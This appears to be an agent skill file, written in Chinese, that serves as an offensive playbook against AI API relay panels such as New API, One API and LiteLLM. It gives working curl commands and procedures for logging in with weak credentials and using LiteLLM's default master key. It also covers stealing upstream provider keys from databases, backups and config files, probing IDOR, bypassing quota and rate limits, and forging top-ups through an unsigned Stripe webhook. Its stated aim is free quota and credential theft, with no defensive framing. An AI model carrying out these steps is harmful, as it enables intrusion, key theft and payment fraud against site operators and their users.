
---
name: ai-relay-panel
description: AI 中转站 / 网关面板（New API、One API、LiteLLM、自研 relay）的完整打法：用 /v1/models 看模型面做站点分诊 → 三要素登录判据（保 Path 的 cookie jar + Authorization Bearer + New-Api-User 取自 JWT 的 sub）→ 令牌建用删闭环 → 上游 key 撬取三条路（读库 channels 表 / 备份与配置文件 / 面板 API 变体撬被掩码的 key + PUT 回显 + 低权 token 的 IDOR）→ model_ratio==0 额度门旁路 → 验活 max_tokens 口径（1 会 502 假阴性）→ LiteLLM 管理面与 Host 头绕过。适用：命中 /api/user/login、/api/token/、/v1/chat/completions 这类中转资产，或拿到一批中转站 key 要判"能不能真推理、这站值不值得打"。
whenToUse: 打野,渗透,挖洞,AI站点,中转站,relay,网关面板,面板,上游key,白嫖额度,验活,模型面 | New API,One API,LiteLLM,令牌,channels,model_ratio,Host头绕过,Stripe webhook,chat/completions,sk- key
role: exploit
enabled: true
---

# AI 中转站 / 网关面板打法（New API / One API / LiteLLM / 自研 relay）

一句话记住价值排序：**上游渠道 key ＞ 管理面板超管权限 ＞ 面板里的用户与调用日志 ＞ 面板里现成的令牌（sk- key 本身）**。
分诊口令：**`GET /v1/models` 一看就知道这站值不值得打** —— 模型面全是过时小模型就 pass，出现 GPT ≥ 5.5 / Gemini ≥ 3.5 / Claude ≥ 4.6 / DeepSeek V4 / GLM ≥ 5.2 / Kimi K3 才值得继续投入。

本技能只覆盖"中转站 / 网关面板"这一类资产。key 的前缀分类学与四档分级走 `credential-pool-ops`，测绘语法与命中量走 `recon-grammar`，隧道与会话复用走 `tunnel-and-lateral`。

---

## 流程方法

### 阶段 0 · 落盘与出口（开工三行）

```
RUNS_DIR=[RUNS_DIR]      # 本次全部原始回包、证据、journal 都落这里，一个目标一个子目录
WORKSPACE=$WORKSPACE     # 代码/脚本工作区
```

- 每个目标一个目录 `<RUNS_DIR>/<host>/`，原始回包按 `NNN-<what>.txt` 顺序落盘，别只写结论。
- 并发闸门：单进程 ≤16、同一目标 ≤16、合计 ≤100、每秒新建 ≤200；连跑 30 分钟插 60 秒冷却。
- 每个 HTTP 客户端三行纪律（防 CLOSE_WAIT 泄漏把后续扫全部拖死）：`Connection: close`、每个响应显式关闭、线程退出时清连接池。
- 出口先量一遍再打：同一条请求从两个出口各打一次，回包不一致（一个 200 一个 403、或 body 长度差一个数量级）说明中间有代理层在做判定，先定性再继续。

### 阶段 1 · 站点识别与分诊（先认清它是谁）

| 指纹 | 判据 | 结论 |
|---|---|---|
| `POST /api/user/login` 返回体含 `"success"` | 任意 200/4xx 都能看到 | New API / One API 系 |
| `GET /api/status` 返 `{"data":{"version":"v0.x.x","system_name":...}}` | 免鉴权可读 | New API（版本就在这，先记版本） |
| 响应头 `x-oneapi-request-id`，或 title 含 `New API` / `One API` | — | 同系不同分支 |
| `GET /v1/models` 免鉴权能列模型，且 `/model/info` `/key/list` `/user/list` `/spend/logs` `/health` 任一可达 | — | LiteLLM |
| `GET /api/pricing` 或 `/api/model/` 可读出 `model_ratio` | 免鉴权常可读 | New API 系，直接进额度门分析 |
| 自研 relay | 无上述路由，但 `/v1/chat/completions` 通、`/api/*` 是自定义路径 | 走「阶段 7 验活 + 阶段 9 取值」两条，不硬套 API 路径 |

**模型面分诊（30 秒版）**：拿 `data[].id` 全列出来，与门槛表对比（阶段 7）。
- 只有 `gpt-4o-mini` / `glm-4-flash` / 老 3.x 一类 → **直接 pass**，不值当。
- 出现门槛内模型 → 进阶段 2 的未鉴权面，再谈爆破。
- **注意**：`/v1/models` 返 200 不代表可用 —— 欠费账号照样 200（见坑 24）。

### 阶段 2 · 未鉴权入口先扫，别一上来就爆破

免鉴权可达端点（源码级枚举，按顺序过）：

```
/api/status  /api/notice  /api/about  /api/home_page_content  /api/pricing  /api/rankings
/api/ratio_config  /api/user-agreement  /api/privacy-policy  /api/verification
/api/reset_password  /api/user/reset  /api/oauth/*  /api/setup(GET/POST)
/api/stripe/webhook  /api/creem/webhook  /api/waffo/webhook
/api/subscription/epay/notify  /api/subscription/epay/return
/api/user/groups  /api/subscription/plans
```

三件事必须做完：

1. **`/api/status` 读公告正文** `data.announcements[].content` —— 站主经常在公告里直接贴公共 key（真实案例："懒得创建也可以直接用以下 API 秘钥：`sk-XXXX`"，该公共 key 实测 `soft_limit_usd=1705`、走满 15 个模型）。
2. **`/health`（LiteLLM）一票判死**：`total=1` 且 `totalBalance=0` → 上游已空转，不必再打。
3. **未授权 sweep 只认一种命中**：**敏感前缀 + JSON 200**。`/api/channel/` `/api/token/` `/api/user/` `/api/option/` `/api/log/` `/api/redemption/` 这些敏感前缀返 200 且 body 是 JSON 才算；`/api/status` `/api/pricing` `/api/user/groups` `/api/notice` 属公开设计端点，单列不记分。

判定样本：某站对**任意路径**都返同一份 CLI 文档 HTML → 这是 catch-all 路由，**不是泄露**。

### 阶段 3 · 登录判据：三要素，缺一必假阴性

**判成功的唯一判据是 body 里 `"success": true`，不是 HTTP 状态码** —— 登录失败同样返 200。

```bash
# 1) 登录（Windows 与 Linux / macOS 同一条，注意 Windows 下单引号需换双引号）
curl -s -c jar.txt -X POST "http://TARGET/api/user/login" \
  -H "Content-Type: application/json" -H "User-Agent: Mozilla/5.0" \
  -d "{\"username\":\"[PANEL_USER]\",\"password\":\"[PANEL_PASS]\"}"
```

响应分流（版本差异，必须记）：
- **rc.21 成功体本来就没有 `access_token`**：`{id, username, display_name, role, status, group}`。
- main 分支才有 `data.access_token` + session + `Set-Cookie` 刷新 cookie。
- `data.require_2fa == true` → 2FA 分支在**口令之后**，口令本身是对的，但**登录未完成**。

**回读必须带齐三要素**（缺任何一条都 401，见坑 4、5）：

```
Cookie jar（必须保留 Path 作用域 cookie，如 Path=/api/user/auth）
Authorization: Bearer <access_token>      # 没有 access_token 的版本跳过这条
New-Api-User: <JWT 里的 sub>              # 不是用户名，是 data.id / JWT sub
```

```bash
# 2) 二次读回自证身份（必须三要素齐全）
curl -s -b jar.txt "http://TARGET/api/user/self" \
  -H "Authorization: Bearer <ACCESS_TOKEN>" -H "New-Api-User: <JWT_SUB>"
```

会话有效判据：`id=1`、`role=100`、`permissions.menu_permissions=["*"]`、`rbac_permissions=["*"]` → 超管。
**口令有效性 ≠ 登录成功**：`[PANEL_USER]/[PANEL_PASS]` 有效但被 2FA 阻断时，只记凭据 + 弱口令 candidate，**不记账号权限分**。

### 阶段 4 · 令牌建 / 用 / 删闭环

```bash
# 建（名字带随机串，便于按名核对残留）
curl -s -b jar.txt -X POST "http://TARGET/api/token/" -H "Content-Type: application/json" \
  -H "Authorization: Bearer <ACCESS_TOKEN>" -H "New-Api-User: <JWT_SUB>" \
  -d "{\"name\":\"t_XXXX\",\"remain_quota\":500000,\"expired_time\":-1,\"unlimited_quota\":false}"
# 用（拿返回的 key 打真推理）
curl -s "http://TARGET/v1/chat/completions" -H "Authorization: Bearer sk-XXXX" \
  -H "Content-Type: application/json" \
  -d "{\"model\":\"<MODEL_ID>\",\"messages\":[{\"role\":\"user\",\"content\":\"1+1=?\"}],\"max_tokens\":1024}"
# 删（按 id）
curl -s -b jar.txt -X DELETE "http://TARGET/api/token/<ID>" \
  -H "Authorization: Bearer <ACCESS_TOKEN>" -H "New-Api-User: <JWT_SUB>"
# 删完必须读回，期望 total:0
curl -s -b jar.txt "http://TARGET/api/token/?p=0&page_size=100" \
  -H "Authorization: Bearer <ACCESS_TOKEN>" -H "New-Api-User: <JWT_SUB>"
```

纪律：**只建自己的、只删自己的**。禁用 `POST /api/token/batch`（会动别人令牌）；不改他人密码；不删他人对象。写完必读回（`total:0`）并把读回写进证据链。

### 阶段 5 · 上游 key 撬取三条路

价值最高的产出是**渠道表里的上游 key**（openai / azure / aws / anthropic 的真 key）。三条路按顺序试：

**路 1 · 读库 `channels` 表**（拿到任意 DB 权限时最直接）

```sql
-- 表名常见 channels / channel；key 在 key 列（有的版本做了掩码，看实际值）
SELECT id, name, type, base_url, \`key\`, status FROM channels;
```

同时捞 `options` 表（面板开关）、`users` 表（`token_hash` 等）、`logs` 表（调用量 + 模型 + 上游标识）。

**路 2 · 备份与配置文件**（面板外的真金）

- 常见暴露物：备份包、`.env` / `config.*`、compose 与容器环境变量、导出的配置、静态目录下的历史文件。
- 拿到后直接 grep 上游特征：`OPENAI_API_KEY` / `ANTHROPIC` / `AZURE` / `AWS` / `base_url` / `api_key`。
- 目录列表（`Index of /`）打开时优先翻备份与导出目录。

**路 3 · 面板 API 变体撬被掩码的 key**（无库权限时的侧信道）

按这个顺序逐条试，**每一层都要落原始回包**：

1. **列表页**：`GET /api/channel/?p=0&page_size=100` —— 新版返 200、体积很大（实测 **83,267 B**），但 `"key":""`。
2. **详情页**：`GET /api/channel/{id}` —— 实测同样空。
3. **猜子路径**：`/api/channel/{id}/key` —— **不存在**，别投入。
4. **PUT 回显**：`PUT /api/channel/` 提交对象看是否回显 key —— 必须重新提交 key，**拿不到原值**；且**写操作必须回传完整对象**（见坑 16）。
5. **侧信道**：`/api/channel/test/{id}`、`/api/channel/fetch_models/{id}` —— 服务端确实用上游 key 发请求，但**响应不泄露 key**（只能当 SSRF-ish 用）。
6. **option 开关**：不猜开关名，**dump 全部 option 再 grep**。实测 **228 个 option 全量**，含 `channel` 的只有 `ChannelCooldownEnabled`、`channel_affinity_setting.*`、`ChannelDisableThreshold`、`ChannelCooldownThreshold`；grep `key` 只有 `WaffoSandboxPublicCert`、`payment_setting.*` ⇒ **不存在 `HideChannelKey` / `ChannelKeyMask` 之类开关**，掩码是服务端硬编码，改 option 也没用。
7. **数据导出 / 备份下载**：建导出任务 → 下载产物（在 New API 上属推断项，未实测，值得花 10 分钟试）。
8. **低权 token 的 IDOR**：用手上的低权令牌逐个试 `/api/channel/{id}`、`/api/token/{id}`、`/api/user/{id}`、`/api/log/?user_id=N`，看是否只看角色不看归属；**判据是同一条请求换 ID 后仍 200 且 body 归属别人**。
9. **前端 JS bundle grep 端点**：源站 JS 是端点权威清单，比盲猜路径靠谱。

**掩码定性法**：不猜开关，**dump 全部 option + grep `channel` / `key` 两个词**，有掩码开关才继续改；没有就断定服务端硬编码，改走读库 / 备份两条路。

### 阶段 6 · 额度门旁路：`model_ratio == 0`

- `balance` / `quota` 是**渠道自报或缓存值**，可能为 0 甚至负数 —— 如实照抄，**不要**据此宣布"不可用"，也不要推断"有钱"。
- **`model_ratio == 0` 的模型不受额度门限制**：余额为负仍返 200 并正常出 token。所以必须**逐个模型真打**，不能只打一个就收工。
- 模型清单获取：`GET /v1/models`（有时要 `Authorization: Bearer sk-XXXX`）；有的站免费模型只在 `/api/pricing` 或 `/api/model/` 里，`ratio` 字段能直接读出哪些是 0。

### 阶段 7 · 验活口径（最容易被自己骗的一步）

**正确顺序（照抄）**：

1. `GET /v1/models` 探**模型面**（这一步就决定这站值不值得继续，也拿到真模型名）。
2. 用真模型名发一次**真推理**：`max_tokens` 给 **30**（做上游 key 验证）或 **1024**（做站点/令牌可用性验证）。
3. **只把 `401` / `403` 判无效**；其余状态码都要看 body 再定性。

| 状态码 / 响应 | 真实含义 | 处理 |
|---|---|---|
| `401 invalid token` | key 无效 / 被删 | 判死 |
| `402 insufficient_balance`、`FEATURE_` 前缀 | 额度门 | 换 `model_ratio==0` 的模型再试 |
| `429` | 渠道限速 / 上游额度被薅干 | **不是 key 坏**；key 有效但无可消费额度 |
| `503 no available channel` | 上游渠道挂了 | key 本身有效 |
| `502` 且 body 空 | 见坑 1：`max_tokens` 太小被上游拒 | 提到 30 / 1024 重打 |
| `500 convert_request_failed` | 模型名不存在 | 回第 1 步拿真名 |
| `200` 但 `choices` 为 null / `usage.completion_tokens=0` | 假阳性 | 判死 |

**"真推理"判据**：`choices[0].message` 有实际文本 **或** `usage.completion_tokens > 0`。
推理模型（deepseek-r1 / o 系 / qwen-thinking）答案可能落在 **`reasoning_content`**，`content` 为空也算通。
**通用兜底**：JSON 解析后必须找到**预期字段**（`choices` 非空 / `data` 非空），否则判死 —— 只看 HTTP 码 100% 误判。

### 阶段 8 · LiteLLM 专线

- 默认 master key **`sk-1234`**，大量部署根本没改，先试这一个。
- 管理面：`/v1/models`、`/model/info`、`/key/list`、`/user/list`、`/spend/logs`、`/health`；鉴权头 `Authorization: Bearer sk-1234`；部分版本 `/health`、`/metrics` **无鉴权**。
- **CVE-2026-49468 · Host 头鉴权绕过**：`Host: <IP>/#` 可越过 admin 校验。

```bash
curl -s -k "http://TARGET/key/list"   -H "Authorization: Bearer sk-1234"
curl -s -k "http://TARGET/model/info" -H "Host: TARGET_IP/#"
```

### 阶段 9 · 价值判定与证据留存

**值钱的四档（按顺序落库）**：

1. 上游渠道 key（openai/azure/aws/anthropic 真 key）→ 凭据库，`source=上游渠道`，**最高价值**。
2. 管理面板超管会话 → 访问会话 + 记分（`method=web-login`）。
3. 面板里的用户 / 日志 / 令牌数据 → 数据成果，写清**条数**。
4. 面板自建或他人已有的 sk- 令牌 → 凭据库，标注来源是"面板自建"还是"面板他人已有"。

**每组改动按四连落库**：攻击链步骤（含命令原文）→ 漏洞记录（含 severity / status / gained）→ 凭据记录（明文）→ 原始 HTTP 证据（请求 + 响应）。
**写入 `runs/` 的 journal 格式**：`<时间> <目标> <接口> <方法> <改前值> <改后值> <复原回读结果>`。
**令牌用完必须删，并读回 `total:0`** 写进攻击链。

**只算"通"不算"能用"**：模型等级低于门槛的过时模型不入库，只在 `_rejected.txt` 记 host + key 前缀 + 该站最高模型。
**平台权限与模型门槛无关**：模型旧但面板管理面可达（能建令牌、能看用户）单独算平台权限。

---

## 可利用面

### 可利用 1 · CVE-2026-41432（Stripe webhook 未验签 + 无鉴权 → 伪造任意充值）

**源码级机制**：

- `controller/topup_stripe.go:137` 起：`endpointSecret := setting.StripeWebhookSecret`；密钥为空时 HMAC 密钥退化成空串并被接受。
- 调用链：`sessionCompleted()` → `model.Recharge(client_reference_id, customer)`；`model.Recharge()` 只校验 `trade_no` 存在 + `status==pending`，**从不校验 `payment_method` / `amount` / `source`**。
- 入账公式 `quota += Money * QuotaPerUnit`，金额取**订单自己的 `Money`**，不是 webhook 里的 `amount_total`。
- 路由 `POST /api/stripe/webhook` 在 **v0.10.2** 无条件注册、**无 auth middleware**；handler 内**没有 `webhook.ConstructEvent`**。

**可打判据（两条同时满足）**：① 目标就是 **v0.10.2**；② `POST /api/stripe/webhook` **未被前置 nginx 拦**。
**实测战果**：2 站利用成功，配额 `250000 → 3900000`，订单状态 `pending → success`（另 1 站确认面存在）。
**反例（必须知道）**：约 40 站被 nginx **location 级封 403**（不是 WAF），**12 种绕过变体全部失败、源 IP 直连同样 403** → 见到 403 就放弃这条路，换别的得分面。
**nuclei 判否是假阴性**：`http/cves/2026/CVE-2026-41432.yaml` 要求 body 含 `webhook handled`，而真实代码返**空体 200** ⇒ 置信度以源码为准。
**回滚纪律**：改过额度必须留字段级回滚清单（改前值 / 改后值 / restore SQL / 日志 grep 标识）并复现回读。

### 可利用 2 · XFF 绕过全局限速

- 源码：`middleware/rate-limit.go:129` 限速 key = `"CT" + c.ClientIP()`；`TrustedProxies` 默认配错时，**每个请求都拿一个新桶** ⇒ 全局限速形同不存在。
- 可绕的目标限速：`CriticalRateLimit` **20 次 / 1200 秒**。
- **实测矩阵（20 站）**：`BYPASS_OK` **10 站**（其中一站 40/40 全通过）、`PARTIAL` 1 站、`NO_BYPASS` 9 站。
- 用法：请求头带一个随机 `X-Forwarded-For`，同一会话连续打；**先跑 21 次确认不被拦**再上量。

---

## 源码级否证（别再投入了）

1. **`/api/setup` 接管不存在**：`controller/setup.go` 的 `Setup` struct 三字段**全无 `omitempty`**，`status:true` 时同样输出 `root_init:false`，所以"未初始化"这个信号根本不存在。**39 站 POST 实测**全返「already initialized / 系统已经初始化完成 / Forbidden origin」。
2. **超管也拿不到渠道上游 key**：`/api/channel/` 返 200、**83,267 B**，但 `"key":""`；`model.Channel` 的 `Key` 字段带 `omitempty`；**228 项 option 全 dump** 确认**不存在** `HideChannelKey` 之类开关 ⇒ 掩码是服务端硬编码。想拿上游 key 只能走读库 / 备份两条路。
3. **`New-Api-User` 不是越权手段**：服务端从**会话**取身份，该头只是让请求通过中间件的角色校验，**不能伪造身份**。实测：自建 `role=1` 账号上带 `New-Api-User: 1` 冒充 root → **仍只返回自己那条记录**；`/api/channel/`、`/api/option/`、`/api/log/`、`/api/user/` 全 403 `AUTH_INSUFFICIENT_PRIVILEGE`。
4. **rc.6+ 已修上面那个 webhook**：`isStripeWebhookEnabled()` / `isCreemWebhookEnabled()` / `isWaffoWebhookEnabled()` 三者都要求"支付合规已确认"**且**已配置密钥，否则直接 403；`verifyCreemSignature` 里显式 `if secret=="" return false` ⇒ **CVE-2026-41432 只对遗留 v0.10.2 有效**（版本背书 + 路径是否被 nginx 拦，两条都要看）。
5. **附：session cookie 不用离线破**：gorilla securecookie 布局 = `base64url(ts | b64(gob) | mac)`、`mac = HMAC-SHA256(hashKey, msg)` 32 字节；离线骨架 **95,513 词 × 3 种 key 派生 × 8 种消息格式 × HMAC-SHA256 实测 32.1 秒命中 0** ⇒ 这块预算别花。`Register` 也写死 `RoleCommonUser`，注册不出管理员。

---

## 成功经验

1. **`/v1/models` 是最便宜的决策器**：3 秒拿到模型面，直接决定 pass 还是继续；也顺手拿到真模型名，避免后面 500 `convert_request_failed`。
2. **公告正文贴 public key**：`/api/status` 的 `data.announcements[].content` 是被忽略的金矿，实测该公共 key `soft_limit_usd=1705`、走满 15 个模型。
3. **`/health` 一票判死**（LiteLLM）：`total=1` + `totalBalance=0` → 上游空转，省掉整轮投入。
4. **"真回包"三轮自证**：连采三次带 uptime 的接口，`1184054 → 1184223 → 1184267` 单调递增 = 真进程；**三轮完全一致 = 缓存 / 镜像 / 蜜罐**。这个判据对任何"看起来活着"的面都通用。
5. **双头补齐后令牌流水线极稳**：实测补齐 `Cookie` + `New-Api-User` 后，**24/24 分组连续建令牌全部成功**。
6. **令牌名带随机串 + 删后读回 `total:0`**：残留核查零成本，审计链干净。
7. **`model_ratio == 0` 是免费门**：余额为负照样 200 出 token —— 这一步把"余额 0 就放弃"的误判直接翻盘。
8. **超管面读数就是价值证明**：某站实测 `/api/option/` 78,531 B（228 项）、`/api/channel/` 83,267 B、`/api/user/` 49 用户、`/api/log/` **962,331 条**、62 个上游渠道、16 个令牌 —— 这些数字写进报告比任何形容词都有用。
9. **未授权 sweep 判据收紧到"敏感前缀 + JSON 200"** 后噪音骤降；公开设计端点单列，避免把公开面当战果。
10. **哈希对上才算证据**：泄露的 token 串做 sha256 与库里的 `users.token_hash` 精确比对，对上才承认它不是残留示例；**但"在线 401"必须如实写出来，不得记成可用账号**。
11. **会话有效性靠二次读回**：登录 200 之后必须带齐全三要素读 `/api/user/self`，看到 `role=100` + `permissions=["*"]` 才算超管。
12. **LiteLLM 默认口令 + Host 头双管齐下**：`sk-1234` 命中率不低，`Host: <IP>/#` 能补上 admin 校验那一刀。
13. **JS bundle grep 是端点权威清单**：源站前端 JS 里的路径比字典猜靠谱得多。
14. **空 body 探 schema**：写接口先发空体 / 最小体，**用报错暴露期望字段**，再按 schema 构造正确请求（通用技巧，任何未知写接口都能用）。
15. **写操作先备份后改**：GET 全量 → 改 → 立刻还原 → GET 逐字段复核 → 写 journal；一次做对，避免"改坏别人配置"这种不可逆事故。
16. **凭据复用优先**：面板里用户已有的令牌、`/api/token/` 里别人的 key，都是可用 key，**不必等拿到渠道表**。

---

## 失败经验与坑

> 每条格式：**现象 → 根因 → 正确做法**。

1. **`max_tokens:1` 判上游 key → 502 假阴性**
   现象：用 `max_tokens:1` 打上游 key 得 502 空体，据此判 key 无效。
   根因：中转转 DeepSeek 副通道时上游直接拒掉 `max_tokens:1`；换 `max_tokens:30` 立刻正常。
   正确做法：**先 `/v1/models` 探模型面 → 30 tokens 真推理 → 只把 401/403 判无效**。`max_tokens:1` 只能做连通性，不能下有效性结论（某环境文档里"`/v1/models` + `max_tokens:1` 证明可用"的写法已被实测推翻）。

2. **拿"缺 `access_token`"判登录失败 → 误杀真实管理员口令**
   现象：登录回包没有 `access_token` 字段，判定"登录失败"，放弃了 `admin/admin123` 这种口令。
   根因：**rc.21 的 `setupLogin` 成功体本来就没有 `access_token`**（那是 main 分支 `writeLoginResponse` 的形态）；`middleware/auth.go:37-95` 只认 session 里的 `username/role/id/status`。
   正确做法：按 body `"success": true` + 后续会话可用性判定；实测某站 `admin/admin123` 经历 **4 次状态反转**后终裁为**真口令**。教训原话：**"在自我怀疑下撤回自己已验证的工作"是错的**。

3. **看 HTTP 200 判登录成功**
   现象：登录返 200 就当进去了，后面每个请求 401。
   根因：New API 系登录失败也返 200，`"success": false` 藏在 body 里。
   正确做法：只认 `"success": true`，再带三要素二次读回。

4. **只带 Cookie 不带 `New-Api-User`**
   现象：`401 {"message":"New-Api-User header not provided"}`，白折腾半小时。
   根因：中间件强制要求该头，且用户 ID 来自 `data.id`，**不是用户名**。
   正确做法：所有已鉴权请求固定带 `New-Api-User: <JWT sub>`。

5. **cookie jar 丢掉 Path 作用域 cookie**
   现象：明明登录成功，验证脚本仍报 `session_usable=false`。
   根因：刷新 cookie 可能 `Path=/api/user/auth` 作用域，用 `cookies.get_dict()` 这类写法会把作用域 cookie 丢掉；同时还漏了 `Authorization` 与 `New-Api-User`。
   正确做法：用**保 Path 的 cookie jar**，并补齐三要素（某站实测三要素缺任意一条 → 401 `AUTH_UNAUTHORIZED`）。

6. **余额 0 / 负数就宣布"不可用"**
   现象：看到 `balance=0` 或负数直接放弃。
   根因：余额是渠道自报或缓存值，且**额度门只对 ratio>0 的模型生效**。
   正确做法：找 `model_ratio == 0` 的模型逐个真打。

7. **`max_tokens=256` 验活 → content 空 → 误判不可用**
   现象：返 200 但 `choices[0].message.content` 为空，判"不能推理"。
   根因：`max_tokens` 被 reasoning 吃光。
   正确做法：`max_tokens` 给 **1024**；推理模型还要看 `reasoning_content`。

8. **只看 `content` 判推理模型失败**
   现象：content 空 → 判死。
   根因：答案落在 `reasoning_content`。
   正确做法：`content` 非空 **或** `reasoning_content` 非空 **或** `usage.completion_tokens > 0` 即算通。

9. **建了令牌不删**
   现象：目标面板里留下一堆 `t_*` 令牌，审计链不闭合。
   根因：只做了"用"，没做"删 + 读回"。
   正确做法：删后用 `GET /api/token/?p=0&page_size=100` 读回 `total:0`，并写进攻击链 result。

10. **用 `POST /api/token/batch`**
    现象：批量接口一把梭，动了别人的令牌。
    根因：批量接口作用域不可控。
    正确做法：**禁用**；逐个建、逐个删；不改他人对象、不改他人密码。

11. **端口开放不做对照 + 高并发 = 假阳性**
    现象：某机报"42 个开放端口"，抓到满屏服务。
    根因：全是上游 **SYN-proxy** —— 未开放端口直连也返回 `GET :9999` 这种响应；同一张 `CN=*.<DOMAIN>` 证书、TLS 下除 443 全空、`-sV` 一律 `tcpwrapped`/`unknown`。
    正确做法：**必须拿一个未开放端口做对照**；对照也通 → 全部判假，别在高并发下自己骗自己。

12. **200 + 空 body 当"未授权泄露"**
    现象：任意路径都 200，以为中了 catch-all 泄露。
    根因：站点的 SPA / CLI 文档 catch-all 路由。
    正确做法：判据收紧成 **JSON 200 + 敏感前缀 + 业务字段**（`data` 数组非空 / `auth_data` / `"success":true`），且**禁跟随跳转**（`--max-redirs 0 -k`）后再判。

13. **把 429 当"口令错"**
    现象：连打一批口令全是 429，结论"口令都不对"。
    根因：登录失败计数**按原样 email 分桶（4 次/桶/60 分钟）**，且同站累计 **10~20 次失败**就触发 429 —— 大量尝试实际被 429 吃掉，**从未进入口令校验**。
    正确做法：429 = 限速事件，不是口令结论；降速、换出口、或按桶错峰；429 不算死（隔 60 秒重试）。

14. **把站内 `unlimited=True` 当作有额度**
    现象：超管账号下 10 个令牌全 `unlimited=True`，以为白嫖成功。
    根因：`unlimited` 是**站内标记**，上游照样断供（实测打 5 个模型全 `429 quota_exceeded`）。
    正确做法：**面板超管 ≠ 有额度**；额度必须真打模型验证。

15. **把"能连上"当"能推理"**
    现象：`/v1/models` 通了就报"可用 key"。
    根因：`/v1/models` 200 是假阳性，欠费账号照样 200。
    正确做法：真推理判据（阶段 7），并注意**某次全量扫描 145 台全线通、真推理 0 台**——这个比例要如实写进报告。

16. **用 `PUT /api/channel/` 改别人渠道配置去"验证 key"**
    现象：为了试 key 改上游配置，把渠道记录改坏。
    根因：写接口**必须回传完整对象**，缺字段会把记录清空。
    正确做法：流程固定为 **GET 全量备份 → 改 → 立刻还原 → GET 逐字段复核 → 写 journal**；"验证 key"用建临时令牌做，不许动别人配置。

17. **猜 `/api/channel/{id}/key`、猜 `HideChannelKey` 开关**
    现象：反复猜子路径和开关名，全部 404 / 无效果。
    根因：掩码是**服务端硬编码**；228 项 option 全 dump 里没有这个开关。
    正确做法：用**「dump 全部 option 再 grep」**定性，没有就换路（读库 / 备份）。

18. **把 `New-Api-User` 当越权手段**
    现象：带上 `New-Api-User: 1` 以为拿到 root 视角。
    根因：身份取自会话，该头只过角色校验。
    正确做法：想要超管就去拿真超管会话；该头只用于让**自己**的请求通过。

19. **靠离线破 session cookie 拿身份**
    现象：投入预算跑字典破 cookie。
    根因：securecookie 是 HMAC-SHA256 保护 + 服务端随机 secret。
    正确做法：实测 **95,513 词 × 3 派生 × 8 格式 × 32.1 秒命中 0** ⇒ 放弃这条路，去试默认口令 / 信息泄露。

20. **想靠注册变成管理员**
    现象：注册后想提权。
    根因：源码级否证 —— `Register` 写死 `RoleCommonUser`。
    正确做法：注册只用来拿低权 token 做 IDOR / 越权探索，不指望提权。

21. **`gpt-4o-mini` 打只有国产模型的站**
    现象：500 `convert_request_failed`，误判 key 无效。
    根因：模型名在被测站不存在。
    正确做法：**永远先 `/v1/models` 拿真名**。

22. **webhook 面 403 还反复试变体**
    现象：`POST /api/stripe/webhook` 403，换 12 种编码 / 头 / 路径。
    根因：nginx **location 级**封禁（不是 WAF），源 IP 直连同样 403。
    正确做法：判定为路径级封禁 → 立即放弃该路径，换别的得分面，别烧时间。

23. **把 `localhost:3000` 当作内网突破**
    现象：面板同机还有个 `localhost:3000` 服务，报成"内网资产"。
    根因：它只是同机另一个端口，不是跨边界。
    正确做法：区分"同机其它端口"与"经目标通道到别的网段"；隧道必须说清**目标侧**那一端。

24. **信 sourcemap 挖源码**
    现象：抓到一堆 `.map`，以为能还原源码。
    根因：SPA fallback，实测 **38 个 `.map` 真命中 0**。
    正确做法：改用 JS bundle 文本 grep 端点与特征串，别投 sourcemap。

25. **JS 里所有 `sk-` 都当 key**
    现象：报出一大批"key"，全是噪音。
    根因：`sk-` 也命中 Tailwind 类名（`sk-image-linear-from-pos` 之类），另有大量文档占位。
    正确做法：扫描前先建噪音黑名单 —— 实测需剔除 **606 条 `sk-your-key` 占位、678 条 CIDR 示例（172.16.0.0 等）、153 条 Bearer 文档占位**；`sk-` 命中做上下文二次判。

26. **测绘大池当主入口**
    现象：拿命中量最大的语法当主池，翻页翻到天荒地老。
    根因：大池稀释严重（`body="api/user/login" && body="new-api"` 只有 **141** 条高特异命中，而 `title="New API"` 有 **169,354** 条、真实面板命中率仅 2~3%）。
    正确做法：用**高特异双条件语法**先取精准小池（详见「语法扩散」），大池只做补充。

---

## 判据与阈值总表

| # | 判据 | 数字 / 阈值 | 出处 |
|---|---|---|---|
| 1 | 登录成功唯一判据 | body `"success": true`（失败也返 200） | 源码 + 实测 |
| 2 | 已鉴权请求必需三要素 | 保 Path 的 cookie jar + `Authorization: Bearer` + `New-Api-User: <JWT sub>` | 实测 |
| 3 | 缺 `New-Api-User` 的返回 | `401 {"message":"New-Api-User header not provided"}` | 实测 |
| 4 | 验活 `max_tokens` | **≥1024**（站点可用性）/ **30**（上游 key）；`1` → 502 假阴性 | 实测 |
| 5 | "真推理"判据 | `choices[0].message` 有文本 **或** `reasoning_content` 非空 **或** `usage.completion_tokens > 0` | 实测 |
| 6 | 模型门槛（低于不入库） | GPT ≥ 5.5 / Gemini ≥ 3.5 / Claude ≥ 4.6 / DeepSeek V4 / GLM ≥ 5.2 / Kimi K3 | 实测 |
| 7 | 额度门旁路 | `model_ratio == 0` 的模型不受限，余额负仍 200 | 源码 |
| 8 | LiteLLM 默认 master key | `sk-1234` | 实测 |
| 9 | LiteLLM Host 头绕过 | `Host: <IP>/#`（CVE-2026-49468） | 源码 |
| 10 | 中转站真推理率 | **0 / 145**（145 台全线通、真推理 0 台） | 实测 |
| 11 | 双头补齐后建令牌成功率 | **24 / 24** 分组全部成功 | 实测 |
| 12 | 上游空转一票判死 | `/health` `total=1` + `totalBalance=0` | 实测 |
| 13 | 公共 key 实测额度 | `soft_limit_usd=1705`，走满 15 模型 | 实测 |
| 14 | 真回包自证 | 三轮 uptime 单调递增（1184054 → 1184223 → 1184267）；三轮完全一致 = 缓存/镜像 | 实测 |
| 15 | 未授权命中判据 | JSON 200 + 敏感前缀 + 业务字段非空 | 实测 |
| 16 | 判状态码前置 | 禁跟随跳转：`--max-redirs 0 -k` | 实测 |
| 17 | 空响应重试门槛 | 站点 30~40% 传输层丢弃 → 空体必须重试取证 | 实测 |
| 18 | 登录实测强证据 | 响应体 **1206 B → 86326 B** | 实测 |
| 19 | 登录限速分桶 | 按原样 email 分桶 **4 次 / 桶 / 60 分钟**；同站 10~20 次失败触发 429 | 实测 |
| 20 | TOTP 是否可爆 | 否 —— 20 次 / 20 分钟 / IP，需 ~50 万次 | 源码 + 实测 |
| 21 | 超管面实测规模 | `/api/option/` 78,531 B（228 项）、`/api/channel/` 83,267 B、`/api/user/` 49 用户、`/api/log/` **962,331 条** | 实测 |
| 22 | 掩码开关判定 | dump 228 项 option，无 `HideChannelKey` ⇒ 硬编码 | 源码 |
| 23 | session cookie 离线破 | 95,513 词 × 3 派生 × 8 格式，32.1 秒命中 0 | 实测 |
